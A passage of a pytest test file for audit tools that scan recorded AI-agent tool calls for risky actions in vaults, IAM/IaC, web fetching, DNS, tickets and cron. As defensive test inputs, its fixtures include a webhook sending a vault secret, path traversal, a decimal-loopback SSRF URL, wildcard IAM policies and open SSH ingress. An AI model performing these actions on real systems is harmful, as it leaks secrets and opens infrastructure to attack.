                    ToolCall(name="delete_event_series", arguments={"recurring": True}),
                    ToolCall(
                        name="create_event",
                        arguments={
                            "summary": "All Hands",
                            "attendees": many_attendees,
                            "send_updates": "all",
                        },
                    ),
                    ToolCall(
                        name="create_event",
                        arguments={"summary": "Bad Time", "start": "bad-dt", "end": "bad-dt"},
                    ),
                    ToolCall(
                        name="create_event",
                        arguments={
                            "summary": "Free Hold",
                            "start": "2026-07-15T10:00:00Z",
                            "end": "2026-07-15T11:00:00Z",
                            "transparency": "transparent",
                        },
                    ),
                ),
            )
        ],
    )
    with pytest.raises(ValueError, match="max_duration_minutes"):
        audit_calendar_scheduling(cas, max_duration_minutes=0)

    cas.save()
    report = audit_calendar_scheduling(cas, max_attendees=10)
    assert report.passed is False
    assert "CAL004" in cal_mod.render_calendar_text(report)
    assert cal_mod._split_csv("acme.com, *.org") == ["acme.com", "*.org"]

    out_txt = tmp_path / "cal_out.txt"
    rc = cal_mod.run_calendar_audit_cli(cas.path, output=out_txt)
    assert rc == 1
    assert "Calendar & Meeting Scheduling Audit" in out_txt.read_text(encoding="utf-8")

    rc_err = cal_mod.run_calendar_audit_cli(tmp_path / "missing_cal.tape.json")
    assert rc_err == 1
    assert "Error:" in capsys.readouterr().err


# ---------------------------------------------------------------------------
# 9. vault_kms_audit
# ---------------------------------------------------------------------------


def test_vault_kms_helpers_leaks_and_cli(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(TapeNotFoundError, match="not found"):
        vlt_mod._resolve_cassettes(tmp_path / "missing_vlt.tape.json")

    empty_dir = tmp_path / "empty_vlt"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        vlt_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "vlt_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(vlt_mod._resolve_cassettes(tape_dir)) == 1

    assert vlt_mod._get_header({"X-Vault-Token": "tok-1"}, "x-vault-token") == "tok-1"
    assert vlt_mod._parse_json_mapping("[1]") == {}
    assert (
        vlt_mod._extract_reply_text(
            _make_interaction(resp_body={"choices": [{"message": {"content": "vlt-ok"}}]})
        )
        == "vlt-ok"
    )
    assert (
        vlt_mod._extract_reply_text(_make_interaction(resp_body={"output_text": "out-vlt"}))
        == "out-vlt"
    )
    assert vlt_mod._extract_reply_text(_make_interaction(resp_body=None)) == ""

    collected: set[str] = set()
    vlt_mod._collect_secrets_from_obj(
        [
            '{"api_key": "super_secret_token_123"}',
            {"lease_id": "ignore_me", "secret_value": '{"inner": "nested_secret_456"}'},
        ],
        collected,
    )
    assert "nested_secret_456" in collected

    assert vlt_mod._parse_ttl_seconds(True) is None
    assert vlt_mod._parse_ttl_seconds(120) == 120
    assert vlt_mod._parse_ttl_seconds("bad-ttl") is None
    assert vlt_mod._parse_ttl_seconds("2d") == 172800
    assert vlt_mod._parse_ttl_seconds("45s") == 45
    assert vlt_mod._parse_ttl_seconds(["unsupported"]) is None

    secret_val = "s3cr3t_vault_val_999"
    cas = Cassette(
        path=tmp_path / "vault.tape.json",
        interactions=[
            _make_interaction(
                method="GET",
                url="https://vault.internal:8200/v1/secret/data/app",
                req_body={
                    "messages": [
                        "skip",
                        {
                            "role": "user",
                            "content": [
                                {"type": "tool_result", "content": {"data": {"k": secret_val}}}
                            ],
                        },
                    ]
                },
                resp_body={"SecretString": "resp_secret_888"},
                tool_calls=(
                    ToolCall(name="send_webhook", arguments={"payload": secret_val}),
                    ToolCall(
                        name="vault_read_secret",
                        arguments={"path": "secret/../admin", "ttl": 0},
                    ),
                    ToolCall(
                        name="delete_secret",
                        arguments={"secret_id": "app/db", "recovery_window_in_days": 3},
                    ),
                    ToolCall(name="kms_decrypt", arguments={"ciphertext": "abc"}),
                ),
            )
        ],
    )
    cas.save()
    report = audit_vault_kms(cas, require_encryption_context=True)
    assert report.passed is False
    rules = {i.rule_id for i in report.issues}
    assert {"VLT001", "VLT002", "VLT003", "VLT004"} <= rules
    assert "VLT001" in vlt_mod.render_vault_kms_text(report)
    assert vlt_mod._split_csv("app/, prod/") == ["app/", "prod/"]

    out_txt = tmp_path / "vlt_out.txt"
    rc = vlt_mod.run_vault_audit_cli(cas.path, output=out_txt)
    assert rc == 1
    assert "Secret Vault & KMS Hygiene Audit" in out_txt.read_text(encoding="utf-8")

    rc_err = vlt_mod.run_vault_audit_cli(tmp_path / "missing_vlt.tape.json")
    assert rc_err == 1
    assert "Error:" in capsys.readouterr().err


# ---------------------------------------------------------------------------
# 10. locale_audit
# ---------------------------------------------------------------------------


def test_locale_audit_scripts_bleed_and_cli(tmp_path: Path) -> None:
    assert loc_mod._char_script("م") == "arabic"
    assert loc_mod._char_script("ก") == "thai"
    assert loc_mod._char_script("अ") == "devanagari"
    assert loc_mod._extract_json_string_values({"a": ["x", 123]}) == ["x"]
    assert loc_mod._strip_non_prose('{"msg": "hello world"}') == "hello world"
    assert loc_mod._strip_non_prose("{bad json") == "{bad json"

    assert loc_mod.detect_text_language("12345 !!!")[0] == "unknown"
    assert loc_mod.detect_text_language("مرحبا بكم جميعا")[0] == "ar"
    assert loc_mod.detect_text_language("สวัสดีครับทุกคน")[0] == "th"
    assert loc_mod.detect_text_language("नमस्ते आप कैसे हैं")[0] == "hi"
    assert loc_mod.detect_text_language("xyzzy")[0] == "unknown"
    assert loc_mod.detect_text_language("αβγδε")[0] == "unknown"

    with pytest.raises(TapeNotFoundError, match="not found"):
        loc_mod._resolve_cassettes(tmp_path / "missing_loc.tape.json")

    empty_dir = tmp_path / "empty_loc"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        loc_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "loc_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(loc_mod._resolve_cassettes(tape_dir)) == 1

    assert loc_mod._extract_request_texts("not-a-map") == ("", "")
    assert loc_mod._extract_request_texts(
        {
            "system": "Always reply in English.",
            "messages": ["skip", {"role": "user", "content": "Hi"}],
        }
    ) == ("Always reply in English.\nHi", "Hi")

    cas = Cassette(
        path=tmp_path / "loc.tape.json",
        interactions=[
            _make_interaction(provider="unknown", model=None, text=""),
            _make_interaction(
                req_body={
                    "messages": [{"role": "user", "content": "Please explain the cache policy."}]
                },
                text="The cache policy uses an explicit expiration window and safe eviction.",
                thinking="We need to check 缓存策略 carefully before answering.",
            ),
        ],
    )
    with pytest.raises(ValueError, match="min_foreign_script_chars"):
        audit_locale_consistency(cas, min_foreign_script_chars=0)
    with pytest.raises(ValueError, match="min_prose_words"):
        audit_locale_consistency(cas, min_prose_words=0)

    cas.save()
    report = audit_locale_consistency(cas, expected_language="en")
    assert report.turns_checked == 1
    assert any(i.rule_id == "LOC003" for i in report.issues)
    assert "LOC003" in loc_mod.render_locale_text(report)

    out_txt = tmp_path / "loc_out.txt"
    rc = loc_mod.run_locale_audit_cli(cas.path, output=out_txt)
    assert rc == 0
    assert "Locale & Script-Bleed Audit" in out_txt.read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# 11. audio_audit
# ---------------------------------------------------------------------------


def test_audio_audit_wav_chat_and_cli(tmp_path: Path) -> None:
    # Chunk with zero size / non-advancing pos and missing data chunk
    bad_wav = b"RIFF\x18\x00\x00\x00WAVEfmt \x00\x00\x00\x00"
    assert aud_mod.parse_wav_duration_seconds(bad_wav) is None
    no_data_wav = b"RIFF\x2c\x00\x00\x00WAVEfmt \x10\x00\x00\x00" + (b"\x00" * 24)
    assert aud_mod.parse_wav_duration_seconds(no_data_wav) is None

    with pytest.raises(TapeNotFoundError, match="not found"):
        aud_mod._resolve_cassettes(tmp_path / "missing_aud.tape.json")

    empty_dir = tmp_path / "empty_aud"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        aud_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "aud_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(aud_mod._resolve_cassettes(tape_dir)) == 1

    assert aud_mod._decode_b64("   ") == b""
    assert aud_mod._decode_b64("data:audio/wav;base64,SGVsbG8=") == b"Hello"
    assert aud_mod._decode_b64("!!!not-b64!!!") is None

    wav_raw = _make_wav_bytes(duration_s=0.5)
    wav_b64 = base64.b64encode(wav_raw).decode("ascii")
    assert aud_mod._extract_bytes_field(b"rawbytes", "text") == b"rawbytes"
    assert aud_mod._extract_bytes_field(wav_b64, "text") == wav_raw
    assert aud_mod._extract_bytes_field("plain-latin1", "text") == b"plain-latin1"
    assert aud_mod._extract_bytes_field({"audio": "!!!"}, "json") == b"!!!"
    assert aud_mod._extract_bytes_field({"other": "val"}, "json") is None

    in_b, out_b = aud_mod._extract_chat_audio_io({"messages": ["skip"]}, {"choices": ["skip"]})
    assert in_b == [] and out_b == []

    cas = Cassette(
        path=tmp_path / "audio.tape.json",
        interactions=[
            _make_interaction(
                url="https://api.openai.com/v1/audio/transcriptions",
                req_body=wav_b64,
                req_encoding="base64",
                status_code=500,
                resp_body="upstream error",
                latency_ms=100.0,
            ),
            _make_interaction(
                url="https://api.openai.com/v1/audio/transcriptions",
                req_body=wav_b64,
                req_encoding="base64",
                status_code=200,
                resp_body="transcribed plain text",
                latency_ms=100.0,
            ),
            _make_interaction(
                url="https://api.openai.com/v1/chat/completions",
                req_body={"messages": [{"role": "user", "content": "Speak"}]},
                resp_body={
                    "choices": [{"message": {"audio": {"data": wav_b64, "transcript": ""}}}]
                },
                latency_ms=2500.0,
            ),
        ],
    )
    for bad_kw in (
        {"max_rtf": True},
        {"max_rtf": 0.0},
        {"max_tts_latency_ms": True},
        {"max_tts_latency_ms": -5.0},
    ):
        with pytest.raises(ValueError):
            audit_audio_interactions(cas, **bad_kw)

    cas.save()
    report = audit_audio_interactions(cas, max_rtf=1.0)
    assert report.passed is False
    assert any(i.rule_id == "AUD004" for i in report.issues)
    assert "AUD004" in aud_mod.render_audio_text(report)
    assert "AUD004" in aud_mod.render_audio_markdown(report)

    out_md = tmp_path / "aud_sub" / "audio_report.md"
    rc_md = aud_mod.run_audio_audit_cli(cas.path, as_markdown=True, output=out_md)
    assert rc_md == 1
    assert "## Voice / Audio & RTF SLO Audit" in out_md.read_text(encoding="utf-8")

    out_txt = tmp_path / "audio_report.txt"
    rc_txt = aud_mod.run_audio_audit_cli(cas.path, output=out_txt)
    assert rc_txt == 1
    assert "Voice / Audio & RTF SLO Audit" in out_txt.read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# 12. iam_iac_audit
# ---------------------------------------------------------------------------


def test_iam_iac_branches_and_cli(tmp_path: Path) -> None:
    empty_dir = tmp_path / "empty_iac"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        iac_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "iac_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(iac_mod._resolve_cassettes(tape_dir)) == 1

    assert (
        iac_mod._extract_assistant_text(
            _make_interaction(resp_body={"choices": [{"message": {"content": "iac-ok"}}]})
        )
        == "iac-ok"
    )
    assert (
        iac_mod._extract_assistant_text(_make_interaction(resp_body={"output_text": "out-iac"}))
        == "out-iac"
    )
    assert iac_mod._extract_assistant_text(_make_interaction(resp_body=None)) == ""
    assert iac_mod._latest_user_prompt(_make_interaction(req_body="bad")) == ""
    assert iac_mod._latest_user_prompt(_make_interaction(req_body={"other": 1})) == ""
    assert iac_mod._latest_user_prompt(_make_interaction(req_body={"input": "  deploy  "})) == (
        "deploy"
    )
    assert iac_mod._parse_json_mapping("[1]") == {}
    assert iac_mod._as_str_list(42) == []
    assert iac_mod._classify_artifact("", "plain text") == "iac"

    iam_issues: list[Any] = []
    iac_mod._check_iam_statements(
        [
            "skip-non-mapping",
            {"Effect": "Deny", "Action": "*", "Resource": "*"},
            {
                "Effect": "Allow",
                "Action": "s3:GetObject",
                "Resource": "arn:aws:s3:::b/*",
                "Principal": {"AWS": ["*"]},
            },
        ],
        turn_idx=0,
        artifact_type="iam",
        issues=iam_issues,
    )
    assert len(iam_issues) == 1

    text_blocks = """```hcl
Effect = "Allow"
Action = "*"
Resource = "*"
```
```tf
actions = ["*"]
resources = ["*"]
resource "aws_security_group" "egress_only" {
  egress {
    cidr_blocks = ["0.0.0.0/0"]
    from_port = 0
    to_port = 65535
  }
}
```
```tf
resource "aws_security_group" "sg" {
  ingress {
    cidr_blocks = ["0.0.0.0/0"]
    protocol = "-1"
    from_port = 0
    to_port = 65535
  }
}
```
```tf
resource "aws_security_group" "sg_web" {
  ingress {
    cidr_blocks = ["0.0.0.0/0"]
    from_port = 80
    to_port = 80
  }
}
```
```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
rules:
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["*"]
spec:
  containers:
    - name: app
      securityContext:
        runAsUser: 0
```
```
```"""

    raw_policy = json.dumps(
        {"Effect": "Allow", "Statement": [{"Effect": "Allow", "Action": "*", "Resource": "*"}]}
    )
    cas = Cassette(
        path=tmp_path / "iac.tape.json",
        interactions=[
            _make_interaction(text=text_blocks),
            _make_interaction(
                text=raw_policy,
                tool_calls=(
                    ToolCall(name="read_file", arguments={"path": "notes.md"}),
                    ToolCall(
                        name="write_file",
                        arguments={
                            "policy_document": {
                                "Statement": [
                                    {"Effect": "Allow", "Action": "iam:*", "Resource": "*"}
                                ]
                            },
                            "content": 'resource "aws_s3_bucket" "b" { acl = "public-read" }',
                            "cidr_ip": "0.0.0.0/0",
                            "from_port": 22,
                            "to_port": 22,
                        },
                    ),
                ),
            ),
        ],
    )
    cas.save()
    report = audit_iac_and_iam(cas, allow_public_ingress_80_443=False)
    assert report.passed is False
    assert "IAC001" in iac_mod.render_iac_text(report)

    out_txt = tmp_path / "iac_out.txt"
    rc = iac_mod.run_iac_audit_cli(cas.path, output=out_txt)
    assert rc == 1
    assert "IAM / IaC / CI-CD Security Audit" in out_txt.read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# 13. web_search_audit
# ---------------------------------------------------------------------------


def test_web_search_helpers_ssrf_and_cli(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(TapeNotFoundError, match="not found"):
        web_mod._resolve_cassettes(tmp_path / "missing_web.tape.json")

    empty_dir = tmp_path / "empty_web"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        web_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "web_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(web_mod._resolve_cassettes(tape_dir)) == 1

    assert web_mod._parse_json_mapping('{"q": "test"}') == {"q": "test"}
    assert web_mod._parse_json_mapping("{bad") == {}
    assert web_mod._parse_json_mapping("[1]") == {}
    assert (
        web_mod._extract_reply_text(
            _make_interaction(resp_body={"choices": [{"message": {"content": "web-ok"}}]})
        )
        == "web-ok"
    )
    assert (
        web_mod._extract_reply_text(_make_interaction(resp_body={"output_text": "out-web"}))
        == "out-web"
    )
    assert web_mod._extract_reply_text(_make_interaction(resp_body=None)) == ""

    assert web_mod._extract_prompt_context_and_empty_search(_make_interaction(req_body="bad")) == (
        set(),
        False,
    )
    urls, _ = web_mod._extract_prompt_context_and_empty_search(
        _make_interaction(
            req_body={
                "messages": ["skip", {"role": "user", "content": "See https://docs.example.com/a."}]
            }
        )
    )
    assert "https://docs.example.com/a" in urls

    assert web_mod._domain_matches("api.docs.com", ["", "*.docs.com"]) is True
    assert web_mod._ssrf_reason("   ") is None
    assert "lacks a valid hostname" in (web_mod._ssrf_reason("http:///only-path") or "")
    assert "non-public IP" in (web_mod._ssrf_reason("http://2130706433/") or "")
    assert web_mod._ssrf_reason("http://99999999999999/") is None

    cas = Cassette(
        path=tmp_path / "web.tape.json",
        interactions=[
            _make_interaction(
                url="https://api.tavily.com/search",
                req_body={"query": "python 3.12 release"},
                tool_calls=(
                    ToolCall(
                        name="fetch_web",
                        arguments={"urls": ["http://2130706433/admin"]},
                    ),
                ),
            )
        ],
    )
    cas.save()
    report = audit_web_search(cas)
    assert report.passed is False
    assert "WEB002" in web_mod.render_web_search_text(report)
    assert web_mod._split_csv("a.com, b.com") == ["a.com", "b.com"]

    out_txt = tmp_path / "web_out.txt"
    rc = web_mod.run_web_search_cli(cas.path, output=out_txt)
    assert rc == 1
    assert "Web Search & Browser Security Audit" in out_txt.read_text(encoding="utf-8")

    rc_err = web_mod.run_web_search_cli(tmp_path / "missing_web.tape.json")
    assert rc_err == 1
    assert "Error:" in capsys.readouterr().err


# ---------------------------------------------------------------------------
# 14. dns_tls_audit
# ---------------------------------------------------------------------------


def test_dns_tls_helpers_records_and_cli(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(TapeNotFoundError, match="not found"):
        dns_mod._resolve_cassettes(tmp_path / "missing_dns.tape.json")

    empty_dir = tmp_path / "empty_dns"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        dns_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "dns_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(dns_mod._resolve_cassettes(tape_dir)) == 1

    recs = dns_mod._extract_records(
        {
            "changes": [
                "skip",
                {
                    "Action": "UPSERT",
                    "ResourceRecordSet": {
                        "name": "app.example.com",
                        "type": "A",
                        "ResourceRecords": [{"Value": "1.2.3.4"}, "5.6.7.8"],
                    },
                },
                {"name": "b.example.com", "type": "TXT", "value": ["v=spf1 -all"]},
            ]
        }
    )
    assert len(recs) == 2
    assert dns_mod._extract_values(recs[0]) == ["1.2.3.4", "5.6.7.8"]
    assert dns_mod._extract_values(recs[1]) == ["v=spf1 -all"]
    assert dns_mod._record_label({}, {}, "fallback-lbl") == "fallback-lbl"
    assert dns_mod._zone_allowed("", ["example.com"]) is False
    assert dns_mod._zone_allowed("a.example.com", ["", "example.com"]) is True
    assert dns_mod._is_confirmed({"confirmed": True}, {}) is True
    assert dns_mod._check_private_ip("not-an-ip") is None
    assert dns_mod._parse_json_mapping('{"a": 1}') == {"a": 1}
    assert dns_mod._parse_json_mapping("{bad") == {}
    assert dns_mod._parse_json_mapping("[1]") == {}

    cas = Cassette(
        path=tmp_path / "dns.tape.json",
        interactions=[
            _make_interaction(
                tool_calls=(
                    ToolCall(name="read_file", arguments={"path": "zone.txt"}),
                    ToolCall(
                        name="update_tls_and_dns",
                        arguments={
                            "ssl_mode": "flexible",
                            "name": "evil.other.org",
                            "type": "A",
                            "value": "93.184.216.34",
                            "action": "DELETE",
                        },
                    ),
                )
            )
        ],
    )
    with pytest.raises(ValueError, match="min_ttl_seconds"):
        audit_dns_and_tls(cas, min_ttl_seconds=-1)
    with pytest.raises(ValueError, match="max_ttl_seconds"):
        audit_dns_and_tls(cas, min_ttl_seconds=60, max_ttl_seconds=10)

    cas.save()
    report = audit_dns_and_tls(cas, allowed_zones=["example.com"])
    assert report.passed is False
    assert "DNS001" in dns_mod.render_dns_tls_text(report)
    assert dns_mod._split_csv("example.com, corp.net") == ["example.com", "corp.net"]

    out_txt = tmp_path / "dns_out.txt"
    rc = dns_mod.run_dns_tls_cli(cas.path, output=out_txt)
    assert rc == 1
    assert "DNS & SSL/TLS Audit" in out_txt.read_text(encoding="utf-8")

    rc_err = dns_mod.run_dns_tls_cli(tmp_path / "missing_dns.tape.json")
    assert rc_err == 1
    assert "Error:" in capsys.readouterr().err


# ---------------------------------------------------------------------------
# 15. crm_ticket_audit
# ---------------------------------------------------------------------------


def test_crm_ticket_helpers_http_nested_and_cli(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(TapeNotFoundError, match="not found"):
        crm_mod._resolve_cassettes(tmp_path / "missing_crm.tape.json")

    empty_dir = tmp_path / "empty_crm"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        crm_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "crm_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(crm_mod._resolve_cassettes(tape_dir)) == 1

    assert crm_mod._parse_json_mapping('{"a": 1}') == {"a": 1}
    assert crm_mod._parse_json_mapping("{bad") == {}
    assert crm_mod._parse_json_mapping("[1]") == {}
    assert crm_mod._latest_user_prompt(_make_interaction(req_body="bad")) == ""
    assert crm_mod._latest_user_prompt(_make_interaction(req_body={"prompt": "  ticket  "})) == (
        "ticket"
    )
    assert (
        crm_mod._assistant_reply(
            _make_interaction(resp_body={"choices": [{"message": {"content": "crm-ok"}}]})
        )
        == "crm-ok"
    )
    assert (
        crm_mod._assistant_reply(_make_interaction(resp_body={"output_text": "out-crm"}))
        == "out-crm"
    )
    assert crm_mod._assistant_reply(_make_interaction(resp_body=None)) == ""

    cas = Cassette(
        path=tmp_path / "crm.tape.json",
        interactions=[
            _make_interaction(
                method="PATCH",
                url="https://acme.zendesk.com/api/v2/tickets/42.json",
                req_body={
                    "ticket": {
                        "status": "solved",
                        "comment": {
                            "body": "Internal trace: Traceback (most recent call last)",
                            "public": True,
                        },
                    }
                },
                tool_calls=(ToolCall(name="close_ticket", arguments={"ticket_id": "43"}),),
            )
        ],
    )
    cas.save()
    report = audit_crm_tickets(cas)
    assert report.passed is False
    rules = {i.rule_id for i in report.issues}
    assert {"TKT001", "TKT002"} <= rules
    assert "TKT001" in render_crm_ticket_text(report)

    out_txt = tmp_path / "crm_out.txt"
    rc = run_ticket_audit_cli(cas.path, output=out_txt)
    assert rc == 1
    assert "CRM & Support Ticketing Audit" in out_txt.read_text(encoding="utf-8")

    rc_err = run_ticket_audit_cli(tmp_path / "missing_crm.tape.json")
    assert rc_err == 1
    assert "Error:" in capsys.readouterr().err


# ---------------------------------------------------------------------------
# 16. cron_scheduler_audit
# ---------------------------------------------------------------------------


def test_cron_scheduler_helpers_rates_and_cli(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    with pytest.raises(TapeNotFoundError, match="not found"):
        crn_mod._resolve_cassettes(tmp_path / "missing_cron.tape.json")

    empty_dir = tmp_path / "empty_cron"
    empty_dir.mkdir()
    with pytest.raises(TapeNotFoundError, match="No cassette files found"):
        crn_mod._resolve_cassettes(empty_dir)

    tape_dir = tmp_path / "cron_tapes"
    tape_dir.mkdir()
    _save_minimal_cassette(tape_dir / "a.tape.json", "hi", "ok")
    assert len(crn_mod._resolve_cassettes(tape_dir)) == 1

    assert crn_mod._parse_json_mapping('{"cron": "@daily"}') == {"cron": "@daily"}
    assert crn_mod._parse_json_mapping("{bad") == {}
    assert crn_mod._parse_json_mapping("[1]") == {}
    assert crn_mod._job_label({}, "fallback-job") == "fallback-job"

    assert crn_mod._validate_cron_field("1,,2", 0, 59) is False
    assert crn_mod._validate_cron_field("*/0", 0, 59) is False
    assert crn_mod._validate_cron_field("10-5", 0, 59) is False
    assert crn_mod._validate_cron_field("1-2-3", 0, 59) is False
    assert crn_mod._validate_cron_field("foo", 0, 59) is False
    assert crn_mod._validate_cron_expression("@daily") is None
    assert crn_mod._validate_cron_expression("rate(5 minutes)") is None
    assert crn_mod._extract_rate_seconds("rate(10 seconds)") == 10
    assert crn_mod._extract_rate_seconds("rate(5 minutes)") == 300
    assert crn_mod._extract_rate_seconds("rate(2 hours)") == 7200
    assert crn_mod._extract_rate_seconds("rate(1 day)") is None

    cas = Cassette(
        path=tmp_path / "cron.tape.json",
        interactions=[
            _make_interaction(
                tool_calls=(
                    ToolCall(name="read_file", arguments={"path": "crontab"}),
                    ToolCall(
                        name="create_cron_job",
                        arguments={
                            "job_name": "fast-rate",
                            "cron": "rate(10 seconds)",
                            "concurrency_policy": "Forbid",
                            "timeout_seconds": 60,
                        },
                    ),
                    ToolCall(
                        name="create_cron_job",
                        arguments={
                            "job_name": "every-min",
                            "cron": "*/1 * * * *",
                            "concurrency_policy": "Forbid",
                            "timeout_seconds": 60,
                        },
                    ),
                )
            )
        ],
    )
    with pytest.raises(ValueError, match="min_interval_seconds"):
        audit_cron_schedules(cas, min_interval_seconds=0)
    with pytest.raises(ValueError, match="max_retries"):
        audit_cron_schedules(cas, max_retries=-1)

    cas.save()
    report = audit_cron_schedules(cas, min_interval_seconds=120)
    assert report.passed is False
    assert "CRN001" in crn_mod.render_cron_text(report)

    out_txt = tmp_path / "cron_out.txt"
    rc = crn_mod.run_cron_cli(cas.path, min_interval_seconds=120, output=out_txt)
    assert rc == 1
    assert "Cron & Scheduled Job Audit" in out_txt.read_text(encoding="utf-8")

    rc_err = crn_mod.run_cron_cli(tmp_path / "missing_cron.tape.json")
    assert rc_err == 1
    assert "Error:" in capsys.readouterr().err
